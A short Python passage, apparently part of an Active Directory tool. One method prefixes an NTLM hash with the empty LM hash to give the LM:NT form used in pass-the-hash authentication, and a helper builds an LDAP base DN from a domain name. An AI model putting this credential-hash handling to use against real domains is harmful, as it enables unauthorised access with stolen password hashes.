            return f"aad3b435b51404eeaad3b435b51404ee:{ntlm_hash}"
        return ntlm_hash

    @staticmethod
    def _domain_to_base_dn(domain: str) -> str:
        """Convert ``corp.local`` to ``DC=corp,DC=local``."""
        return ",".join(f"DC={part}" for part in domain.split("."))
